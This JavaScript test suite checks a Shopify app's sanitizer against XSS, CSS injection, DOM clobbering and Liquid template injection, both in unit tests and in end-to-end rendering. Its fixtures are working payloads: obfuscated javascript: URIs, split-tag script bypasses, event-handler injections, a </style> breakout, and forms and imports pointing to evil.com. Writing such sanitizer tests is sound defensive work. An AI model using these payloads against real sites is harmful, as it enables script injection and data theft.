import assert from "node:assert/strict";
import crypto from "node:crypto";
import { createRequestHandler } from "@remix-run/node";
import {
  sanitizeCustomPageHtml,
  sanitizeCustomCss,
  escapeLiquidDelimiters,
} from "../app/services/sanitize.server.ts";

/**
 * Automated XSS, mXSS, CSS Injection, DOM Clobbering & Liquid SSTI Verification Suite
 * (ACT-06 / MOD-20)
 */

let passed = 0;
function test(name, fn) {
  try {
    fn();
    passed++;
    console.log(`  PASS  ${name}`);
  } catch (err) {
    console.error(`  FAIL  ${name}`);
    throw err;
  }
}

console.log("\n=== 1. Unit Security Tests: sanitizeCustomPageHtml ===");

test("strips classic <script> and uppercase <SCRIPT> tags with payload", () => {
  const out = sanitizeCustomPageHtml(
    '<h2>Title</h2><script>alert("xss")</script><SCRIPT SRC="https://evil.com/x.js"></SCRIPT><p>Safe</p>',
  );
  assert.doesNotMatch(out, /<script/i);
  assert.doesNotMatch(out, /alert\(/i);
  assert.match(out, /<h2>Title<\/h2>/);
  assert.match(out, /<p>Safe<\/p>/);
});

test("defeats nested/split tag bypasses that defeated regex sanitizers", () => {
  const out = sanitizeCustomPageHtml(
    "<scr<script>ipt>alert(1)</scr</script>ipt><script >alert(2)</script ><script/xss>alert(3)</script>",
  );
  assert.doesNotMatch(out, /<script/i);
  assert.doesNotMatch(out, /alert\(2\)|alert\(3\)/i);
});

test("strips inline event handlers including malformed/unquoted variants", () => {
  const out = sanitizeCustomPageHtml(
    '<img src="https://cdn.shopify.com/a.png" onerror=alert(1) onclick="alert(2)" OnMouseOver=`alert(3)` /><div/onmouseover=alert(4)>Hi</div>',
  );
  assert.doesNotMatch(out, /\bon\w+\s*=/i);
  assert.doesNotMatch(out, /alert\(/i);
  assert.match(out, /src="https:\/\/cdn\.shopify\.com\/a\.png"/);
  assert.match(out, /loading="lazy"/);
});

test("blocks HTML-entity, whitespace, and case-obfuscated javascript:/vbscript:/data: URIs", () => {
  const payloads = [
    '<a href="javascript:alert(1)">a</a>',
    '<a href="JaVaScRiPt:alert(1)">b</a>',
    '<a href="java&#x09;script:alert(1)">c</a>',
    '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)">d</a>',
    '<a href="vbscript:msgbox(1)">e</a>',
    '<a href="data:text/html,<script>alert(1)</script>">f</a>',
    '<a href="//evil.com/phish">g</a>',
    '<img src="data:image/svg+xml,<svg onload=alert(1)>">',
  ];
  for (const p of payloads) {
    const out = sanitizeCustomPageHtml(p);
    assert.doesNotMatch(out, /javascript:|vbscript:|data:|\/\/evil\.com/i, `Failed payload: ${p} -> ${out}`);
  }
});

test("discards dangerous executable containers and their inner content (iframe, svg, math, object, embed, template, style, form)", () => {
  const out = sanitizeCustomPageHtml(
    [
      '<iframe src="https://evil.com" srcdoc="<script>alert(1)</script>">fallback</iframe>',
      '<svg onload="alert(1)"><script>alert(2)</script><a xlink:href="javascript:alert(3)">x</a></svg>',
      '<math><mtext><script>alert(4)</script></mtext></math>',
      '<object data="javascript:alert(5)"></object>',
      '<embed src="https://evil.com/a.swf">',
      '<template><script>alert(6)</script></template>',
      '<style>body{background:url(javascript:alert(7))}</style>',
      '<form action="https://evil.com"><input name="cc" /><button>Steal</button></form>',
      "<p>Legit content</p>",
    ].join(""),
  );
  assert.doesNotMatch(out, /<(iframe|svg|math|object|embed|template|style|form|input|button|script)/i);
  assert.doesNotMatch(out, /alert\(/i);
  assert.match(out, /<p>Legit content<\/p>/);
});

test("validates inline CSS via PostCSS: keeps safe styles, strips url(), expression(), position:fixed, z-index", () => {
  const out = sanitizeCustomPageHtml(
    '<div style="color:#112233; background:url(javascript:alert(1)); width:expression(alert(2)); position:fixed; z-index:99999; padding:16px; border-radius:8px;">Card</div>',
  );
  assert.match(out, /color:#112233/i);
  assert.match(out, /padding:16px/i);
  assert.match(out, /border-radius:8px/i);
  assert.doesNotMatch(out, /url\(|expression\(|position|z-index|javascript:/i);
});

test("sanitizes srcset URLs and blocks javascript:/data: smuggling", () => {
  const out = sanitizeCustomPageHtml(
    '<img src="https://cdn.shopify.com/1.jpg" srcset="javascript:alert(1) 1x, //evil.com/x.jpg 2x, https://cdn.shopify.com/2.jpg 2x" alt="Hero">',
  );
  assert.doesNotMatch(out, /javascript:|evil\.com/i);
  assert.match(out, /srcset="https:\/\/cdn\.shopify\.com\/2\.jpg 2x"/);
});

test("enforces rel=noopener noreferrer on target=_blank links", () => {
  const out = sanitizeCustomPageHtml(
    '<a href="https://example.com" target="_blank">External</a><a href="https://example.com" target="evil_frame">BadTarget</a>',
  );
  assert.match(out, /target="_blank"/);
  assert.match(out, /rel="noopener noreferrer"/);
  assert.doesNotMatch(out, /evil_frame/);
});

test("blocks DOM clobbering IDs while preserving safe merchant IDs", () => {
  const out = sanitizeCustomPageHtml(
    '<a id="location" href="https://example.com">x</a><div id="portal-root">y</div><div id="portal-tab-panel-orders">z</div><section id="vip-perks">ok</section>',
  );
  assert.doesNotMatch(out, /id="location"|id="portal-root"|id="portal-tab-panel-orders"/);
  assert.match(out, /id="vip-perks"/);
});

test("neutralizes raw Shopify Liquid SSTI (including split-tag bypasses) while preserving merge placeholders", () => {
  const out = sanitizeCustomPageHtml(
    '<p>Hello {customer.firstName}! {{ shop.permanent_domain }} {% assign pwn = 1 %} {<script></script>{ customer.email }}</p>',
  );
  assert.match(out, /\{customer\.firstName\}/);
  assert.doesNotMatch(out, /\{\{|\}\}|\{%|%\}/);
  assert.match(out, /&#123;&#123;/);
  assert.match(out, /&#123;%/);
});

test("preserves legitimate rich merchant HTML (headings, tables, lists, links, mailto, tel, inline styles)", () => {
  const legit = [
    '<section class="vip-banner" style="background-color:#FAF7F2; padding:24px; border:1px solid #E5E7EB; border-radius:12px;">',
    '<h2 style="color:#0F172A; font-size:22px;">Welcome {customer.firstName}</h2>',
    '<p>You have placed <strong>{customer.ordersCount}</strong> orders at {shop.name}.</p>',
    '<ul><li>Free shipping</li><li>Priority support: <a href="mailto:help@store.com">Email</a> / <a href="tel:+15551234567">Call</a></li></ul>',
    '<table><thead><tr><th>Tier</th><th>Benefit</th></tr></thead><tbody><tr><td>Gold</td><td>10% Off</td></tr></tbody></table>',
    "</section>",
  ].join("");
  const out = sanitizeCustomPageHtml(legit);
  assert.match(out, /<section class="vip-banner"/);
  assert.match(out, /<h2>|<h2 style=/);
  assert.match(out, /mailto:help@store\.com/);
  assert.match(out, /tel:\+15551234567/);
  assert.match(out, /<table><thead><tr><th>Tier<\/th>/);
  assert.match(out, /\{customer\.firstName\}/);
  assert.match(out, /\{customer\.ordersCount\}/);
  assert.match(out, /\{shop\.name\}/);
});

console.log("\n=== 2. Unit Security Tests: sanitizeCustomCss ===");

test("prevents </style> breakout, <script> injection, @import, expression(), and Liquid SSTI", () => {
  const dirtyCss = [
    '@import url("https://evil.com/leak.css");',
    ".portal-btn { color: #111; background: url(javascript:alert(1)); width: expression(alert(2)); behavior: url(x.htc); }",
    "</style><script>alert(3)</script><style>",
    "/* {{ shop.email }} {% assign a = 1 %} */",
    "@media (max-width: 768px) { .portal-card > .title { font-size: 14px !important; }}",
  ].join("\n");
  const out = sanitizeCustomCss(dirtyCss);
  assert.doesNotMatch(out, /<\/style|<script|@import|javascript:|expression\(|behavior\s*:/i);
  assert.doesNotMatch(out, /\{\{|\}\}|\{%|%\}/);
  // Preserves legitimate CSS rules, child combinators (>), and valid @media closing braces
  assert.match(out, /\.portal-btn/);
  assert.match(out, /\.portal-card > \.title \{ font-size: 14px !important; \} \}/);
});

test("escapeLiquidDelimiters handles empty/null safely", () => {
  assert.equal(escapeLiquidDelimiters(""), "");
});

console.log("\n=== 3. End-to-End Signed App Proxy SSR Verification ===");

const SHOP = "sanitizer-e2e-test.myshopify.com";
const API_SECRET = process.env.SHOPIFY_API_SECRET || "sanitizer-test-secret";
process.env.SHOPIFY_API_KEY = process.env.SHOPIFY_API_KEY || "sanitizer-test-key";
process.env.SHOPIFY_API_SECRET = API_SECRET;
process.env.SHOPIFY_APP_URL = process.env.SHOPIFY_APP_URL || "https://sanitizer-test.example.com";

function buildSignedProxyUrl(basePath, extraParams = {}) {
  const params = {
    shop: SHOP,
    path_prefix: "/apps/customerdashboard",
    timestamp: String(Math.floor(Date.now() / 1000)),
    ...extraParams,
  };
  const sorted = Object.keys(params)
    .sort()
    .map((k) => `${k}=${params[k]}`)
    .join("");
  const signature = crypto
    .createHmac("sha256", API_SECRET)
    .update(sorted)
    .digest("hex");
  return `https://sanitizer-test.example.com${basePath}?${new URLSearchParams({ ...params, signature }).toString()}`;
}

async function runE2E() {
  const { PrismaClient } = await import("@prisma/client");
  const prisma = new PrismaClient();
  try {
    // Seed a malicious CustomPage & CustomCss directly in DB (bypassing CMS save)
    // to prove render-time sanitization protects even legacy/direct DB rows!
    await prisma.portalConfig.upsert({
      where: { shop: SHOP },
      update: {
        customCss: '.portal-test { color: #222; }</style><script>window.__CSS_XSS__=1</script>',
      },
      create: {
        shop: SHOP,
        portalTitle: "Sanitizer E2E Store",
        customCss: '.portal-test { color: #222; }</style><script>window.__CSS_XSS__=1</script>',
      },
    });
    await prisma.customPage.upsert({
      where: { shop_slug: { shop: SHOP, slug: "xss-audit" } },
      update: {
        title: "Security Audit Tab",
        isEnabled: true,
        content:
          '<h3>Hello {customer.firstName}</h3><img src="x" onerror="window.__HTML_XSS__=1"><svg onload="alert(1)"><script>alert(2)</script></svg><a href="java&#x09;script:alert(3)">bad</a><p>{{ shop.email }}</p>',
      },
      create: {
        shop: SHOP,
        title: "Security Audit Tab",
        slug: "xss-audit",
        isEnabled: true,
        content:
          '<h3>Hello {customer.firstName}</h3><img src="x" onerror="window.__HTML_XSS__=1"><svg onload="alert(1)"><script>alert(2)</script></svg><a href="java&#x09;script:alert(3)">bad</a><p>{{ shop.email }}</p>',
      },
    });

    const serverBuild = await import("../build/server/index.js");
    const handleRequest = createRequestHandler(serverBuild, "production");

    const url = buildSignedProxyUrl("/customerdashboard", { tab: "xss-audit" });
    const res = await handleRequest(new Request(url, { method: "GET" }));
    const body = await res.text();

    assert.equal(res.status, 200, `Expected HTTP 200, got ${res.status}`);
    // Verify CustomPage panel rendered with safe Liquid merge tag
    assert.match(body, /id="portal-tab-panel-xss-audit"/);
    assert.match(body, /<h3>Hello \{\{ customer\.first_name \| escape \}\}<\/h3>/);
    // Verify zero XSS payloads survived in rendered Liquid output
    assert.doesNotMatch(body, /__HTML_XSS__|__CSS_XSS__/);
    assert.doesNotMatch(body, /<svg onload=/i);
    assert.doesNotMatch(body, /\{\{\s*shop\.email\s*\}\}/);
    // Verify custom CSS preserved valid rule without </style> breakout
    assert.match(body, /\.portal-test \{ color: #222; \}/);
    passed++;
    console.log("  PASS  End-to-end signed App Proxy SSR neutralizes DB-stored HTML XSS, CSS breakout, and Liquid SSTI");
  } finally {
    await prisma.customPage.deleteMany({ where: { shop: SHOP } }).catch(() => {});
    await prisma.portalConfig.deleteMany({ where: { shop: SHOP } }).catch(() => {});
    await prisma.$disconnect();
  }
}

await runE2E();
console.log(`\nALL ${passed} SECURITY CHECKS PASSED.\n`);
